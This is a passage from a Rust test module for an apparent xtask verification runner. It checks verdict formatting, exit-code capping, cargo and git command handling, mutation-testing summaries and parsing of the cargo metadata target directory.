             verify: 1 passed, 2 failed (tests, npm)\n"
        );
        assert_eq!(code, 2);
    }

    #[test]
    fn drive_returns_0_when_every_stage_passes() {
        let (output, code) = drive_to_string(vec![
            ("fmt", Verdict::Pass(None)),
            ("deny", Verdict::Pass(None)),
        ]);
        assert_eq!(output, "PASS fmt\nPASS deny\nverify: 2 passed, 0 failed\n");
        assert_eq!(code, 0);
    }

    #[test]
    fn drive_counts_a_skipped_stage_apart_from_the_passes_and_the_failures() {
        let (output, code) = drive_to_string(vec![
            ("fmt", Verdict::Pass(None)),
            (
                "gate-mutation",
                Verdict::Skip("nothing under a/** changed".to_owned()),
            ),
            (
                "design-mutation",
                Verdict::Skip("nothing under b changed".to_owned()),
            ),
        ]);
        assert_eq!(
            output,
            "PASS fmt\nSKIP gate-mutation: nothing under a/** changed\n\
             SKIP design-mutation: nothing under b changed\n\
             verify: 1 passed, 2 skipped, 0 failed\n"
        );
        assert_eq!(code, 0);
        let (output, code) = drive_to_string(vec![
            ("tests", Verdict::Fail(None)),
            ("web-mutation", Verdict::Skip("why".to_owned())),
        ]);
        assert_eq!(
            output,
            "FAIL tests\nSKIP web-mutation: why\nverify: 0 passed, 1 skipped, 1 failed (tests)\n"
        );
        assert_eq!(code, 1);
    }

    #[test]
    fn each_replayed_workflow_names_its_file() {
        for (name, workflow) in REPLAYED {
            assert_eq!(workflow.file(), name, "{workflow:?}");
        }
    }

    #[test]
    fn drive_caps_the_exit_code_at_255() {
        let results = (0..300).map(|_| ("x", Verdict::Fail(None))).collect();
        let (_, code) = drive_to_string(results);
        assert_eq!(code, 255);
        let results = (0..255).map(|_| ("x", Verdict::Fail(None))).collect();
        let (_, code) = drive_to_string(results);
        assert_eq!(code, 255);
    }

    #[test]
    fn verdict_line_renders_every_shape() {
        assert_eq!(verdict_line("fmt", &Verdict::Pass(None)), "PASS fmt");
        assert_eq!(
            verdict_line("fmt", &Verdict::Pass(Some("n".to_owned()))),
            "PASS fmt (n)"
        );
        assert_eq!(verdict_line("fmt", &Verdict::Fail(None)), "FAIL fmt");
        assert_eq!(
            verdict_line("fmt", &Verdict::Fail(Some("why".to_owned()))),
            "FAIL fmt (why)"
        );
        assert_eq!(
            verdict_line("web-mutation", &Verdict::Skip("why".to_owned())),
            "SKIP web-mutation: why"
        );
    }

    #[test]
    fn run_command_passes_on_success_and_fails_otherwise() {
        assert_eq!(
            run_command(Path::new("."), &["cargo", "version"]),
            Verdict::Pass(None)
        );
        assert_eq!(
            run_command(
                Path::new("."),
                &["cargo", "definitely-not-a-subcommand-xyzzy"]
            ),
            Verdict::Fail(None)
        );
        match run_command(Path::new("."), &["definitely-not-a-program-xyzzy"]) {
            Verdict::Fail(Some(note)) => {
                assert!(
                    note.starts_with("could not start definitely-not-a-program-xyzzy: "),
                    "{note}"
                );
            }
            other => panic!("expected a failure with a note, got {other:?}"),
        }
        assert_eq!(
            run_command(Path::new("."), &[]),
            Verdict::Fail(Some("empty command".to_owned()))
        );
    }

    #[test]
    fn run_cargo_mutants_notes_the_count_of_a_pass_and_fails_otherwise() {
        // `cargo version` prints no summary of cargo-mutants.
        assert_eq!(
            run_cargo_mutants(Path::new("."), &["cargo", "version"]),
            Verdict::Pass(Some("0 mutants tested".to_owned()))
        );
        assert_eq!(
            run_cargo_mutants(
                Path::new("."),
                &["cargo", "definitely-not-a-subcommand-xyzzy"]
            ),
            Verdict::Fail(None)
        );
        match run_cargo_mutants(Path::new("."), &["definitely-not-a-program-xyzzy"]) {
            Verdict::Fail(Some(note)) => {
                assert!(
                    note.starts_with("could not start definitely-not-a-program-xyzzy: "),
                    "{note}"
                );
            }
            other => panic!("expected a failure with a note, got {other:?}"),
        }
        assert_eq!(
            run_cargo_mutants(Path::new("."), &[]),
            Verdict::Fail(Some("empty command".to_owned()))
        );
    }

    #[test]
    fn target_directory_reads_the_target_directory_at_the_top_level() {
        // The metadata of a package can hold a key of that name: it is not the target directory.
        let metadata = r#"{"packages":[{"metadata":{"target_directory":"/not/this"}}],
            "target_directory":"/work/out \\ \"a\"","version":1}"#;
        assert_eq!(
            target_directory(metadata),
            Ok(PathBuf::from("/work/out \\ \"a\""))
        );
    }

    #[test]
    fn target_directory_fails_without_a_target_directory_string() {
        for metadata in [
            "",
            "{",
            "{\"target_directory\":1}",
            "[\"target_directory\"]",
        ] {
            assert!(target_directory(metadata).is_err(), "{metadata}");
        }
        assert_eq!(
            target_directory("{\"version\":1}"),
            Err("cargo metadata gave no target_directory".to_owned())
        );
    }

    #[test]
    fn cargo_metadata_gives_the_target_directory_of_the_config_of_cargo() {
        // `CARGO_BUILD_TARGET_DIR`, which a guess from `CARGO_TARGET_DIR` alone misses, as it
        // misses `build.target-dir`.
        let dir = std::env::temp_dir().join(format!("xtask-target-{}", std::process::id()));
        let output = Command::new("cargo")
            .current_dir(root())
            .args(METADATA)
            .env_remove("CARGO_TARGET_DIR")
            .env("CARGO_BUILD_TARGET_DIR", &dir)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(output.status.success(), "{stderr}");
        let metadata = String::from_utf8(output.stdout).unwrap();
        assert_eq!(target_directory(&metadata), Ok(dir));
    }

    #[test]
    fn run_command_runs_in_the_given_directory() {
        let argv = ["cargo", "locate-project", "--workspace"];
        assert_eq!(run_command(Path::new("."), &argv), Verdict::Pass(None));
        assert_eq!(
            run_command(&std::env::temp_dir(), &argv),
            Verdict::Fail(None)
        );
    }

    #[test]
    fn git_output_returns_stdout_or_the_first_error_line() {
        let version = git_output(Path::new("."), &["--version"]).unwrap();
        assert!(version.starts_with("git version "), "{version}");
        let error =
            git_output(Path::new("."), &["definitely-not-a-git-command-xyzzy"]).unwrap_err();
        assert!(
            error.starts_with("git definitely-not-a-git-command-xyzzy failed: "),
            "{error}"
        );
        assert!(
            error.len() > "git definitely-not-a-git-command-xyzzy failed: ".len(),
            "{error}"
        );
    }

    #[test]
    fn run_commits_fails_with_the_git_reason_outside_a_repository() {
        let dir = std::env::temp_dir().join(format!("xtask-commits-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let verdict = run_commits(&dir);
        std::fs::remove_dir_all(&dir).unwrap();
        match verdict {
            Verdict::Fail(Some(note)) => assert!(
                note.starts_with("git merge-base HEAD origin/main failed: "),
                "{note}"
            ),
            other => panic!("expected a failure with the git reason, got {other:?}"),
        }
    }
}
